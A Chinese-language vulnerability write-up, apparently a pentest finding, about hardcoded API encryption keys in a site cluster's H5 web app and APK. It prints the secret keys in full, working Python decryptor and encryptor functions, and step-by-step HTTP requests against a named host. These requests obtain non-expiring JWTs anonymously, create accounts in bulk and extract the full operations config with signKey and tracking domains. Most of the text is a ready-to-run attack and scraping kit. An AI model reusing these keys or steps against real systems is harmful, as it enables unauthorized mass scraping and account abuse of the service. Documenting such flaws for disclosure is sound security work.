# 背景

该站群 H5 端（Vite SPA）与 APK 端共用一套「API 加密」体系，全部密钥硬编码在公开可下载的前端产物中，任何第三方可离线解密全部 hash:true 响应并批量持有效 token 抓取内容/运营矩阵。加密层实为反爬/反分析混淆，不构成权限提升，定级 low。

# 硬编码密钥（均在公开 JS bundle 中）

- interfaceKey = `vEukA&w15z4VAD3kAY#fkL#rBnU!WDhN`（32B，响应解密根密钥）
- parameterKey / parameterIV = `BxJand%xf5h3sycH`（AES-128-CBC，加密请求参数/body）
- imgKey = `2019ysapp7527`（图片首 100 字节 XOR）
- web-sdk-v1.1.3.js 内 AES-256-GCM key = `en1BNo0VBrN/zi+mI2LO7E9W40ehCBYwC+frBn8s3rQ=`（解 encryptedConfig，GCM tag 实测校验通过，泄出埋点后端 domainList / adDomainList / signKey）

密钥位置：主包 main-*.js 内 `t(xP,"interfaceKey",...)`、`t(xP,"imgKey",...)`、`t(xP,"parameterKey",...)`；web-sdk-v1.1.3.js 内 `_secondGcmKeyBase64="..."`。

# 复现步骤（全部匿名，无需账号）

## 1. 基线：确认响应为 hash:true 加密形态

```
GET /api/app/ping/check HTTP/2
Host: h5.hpdjbqhjec.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/131.0.0.0 Safari/537.36
temp: test
X-User-Agent: pc
```
判据：HTTP 200，返回 `{"code":200,"data":"<base64>","hash":true,"msg":"success"}`。

## 2. 响应解密器 PP（python3 + pycryptodome，离线）

```python
import base64, hashlib
from Crypto.Cipher import AES

INTERFACE_KEY = b"vEukA&w15z4VAD3kAY#fkL#rBnU!WDhN"

def PP(b64_data: str) -> str:
    data = base64.b64decode(b64_data)
    prefix = data[:12]                      # 12 字节随机前缀
    r = INTERFACE_KEY + prefix
    s = hashlib.sha256(r).digest()[8:24]
    u = hashlib.sha256(s + r[:22]).digest()
    h = hashlib.sha256(r[22:] + s).digest()
    key = u[0:8] + h[8:24] + u[24:32]       # 32B → AES-256-CBC
    iv  = h[0:4] + u[12:20] + h[28:32]      # 16B
    cipher = AES.new(key, AES.MODE_CBC, iv)
    plain = cipher.decrypt(data[12:])
    # 去 PKCS7 填充
    pad = plain[-1]
    return plain[:-pad].decode("utf-8", "replace")
```

验证：`PP("Vyl5n9yzd+lWlupzikdc7QNo2s+TywV3fK/iPpj/sjyX1lrLPv569i1MJ7w=")` → `{"response": "pong"}`。

## 3. 请求体加密 wP（登录等 POST 用）

```python
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
import base64, json

PARAM_KEY = b"BxJand%xf5h3sycH"   # key == iv

def wP(obj: dict) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode()
    c = AES.new(PARAM_KEY, AES.MODE_CBC, PARAM_KEY)
    return base64.b64encode(c.encrypt(pad(raw, 16))).decode()
```

## 4. 匿名设备登录 → 无过期 JWT

```
POST /api/app/mine/login/h5 HTTP/2
Host: h5.hpdjbqhjec.com
Content-Type: application/json
temp: test
X-User-Agent: BuildID=com.abc.Butterfly;SysType=pc;DevID=<随机串>;Ver=2.2.0;DevType=iPhone;Terminal=1;IsH5=1;Sid=<UUID>

{"data":"<wP({devID:<同一随机串>, sysType:'pc', isAppStore:false})>"}
```
判据：200 code=200 hash:true，PP 解出用户记录，含 token（JWT payload 仅 `{timestamp, uid}`，无 exp/iat，可无限期持有；devID 客户端自造 → 可无限量批量建号持证）。

## 5. 带 JWT 拉取全量运营配置

```
GET /api/app/ping/domain/h5 HTTP/2
Host: h5.hpdjbqhjec.com
temp: test
X-User-Agent: BuildID=...;DevID=...
Authorization: <上一步 JWT>
```
判据：200，PP 解出 133KB 运营配置：跳转域名、客服/分发域名列表、reportUrl、RSA-1024 公钥 eKey、encryptedConfig。encryptedConfig 用 AES-256-GCM（上述 base64 key）解出埋点后端 domainList / 广告域 adDomainList / signKey。

## 6. APK 侧轮换域同构验证

对任一 api.* 轮换域（如 api.<随机串>.com）重复步骤 1+2：响应同样 hash:true，PP 解出 `{"response":"pong"}` → 同一静态方案覆盖 APP 后端，坐实「会话密钥非静态」不成立（若库中存在 ECDH/动态密钥的猜想即被证伪）。

# 常见失败原因

- 解密乱码：检查是否漏掉前 12 字节前缀、派生序写反（s/u/h 顺序固定，勿改）。
- base64 解错：data 字段直接是标准 base64，不要先 URL decode。
- 接口 401/签名拒绝：确认 X-User-Agent 头各字段齐全（BuildID/SysType/DevID/Ver/DevType/Terminal/IsH5/Sid）。
- 解密忽然失败：服务端可能已改会话派生密钥或加签名校验 → 本条目失效条件。

# 定级与影响

API 本身匿名可访问，加密层仅为反爬混淆。失效增量 = 任意第三方可离线解密全部 API 响应、批量自造 devID 建号持无过期 JWT、抓取全量内容与运营矩阵（含埋点后端/广告域/signKey）。不构成权限提升，定级 low。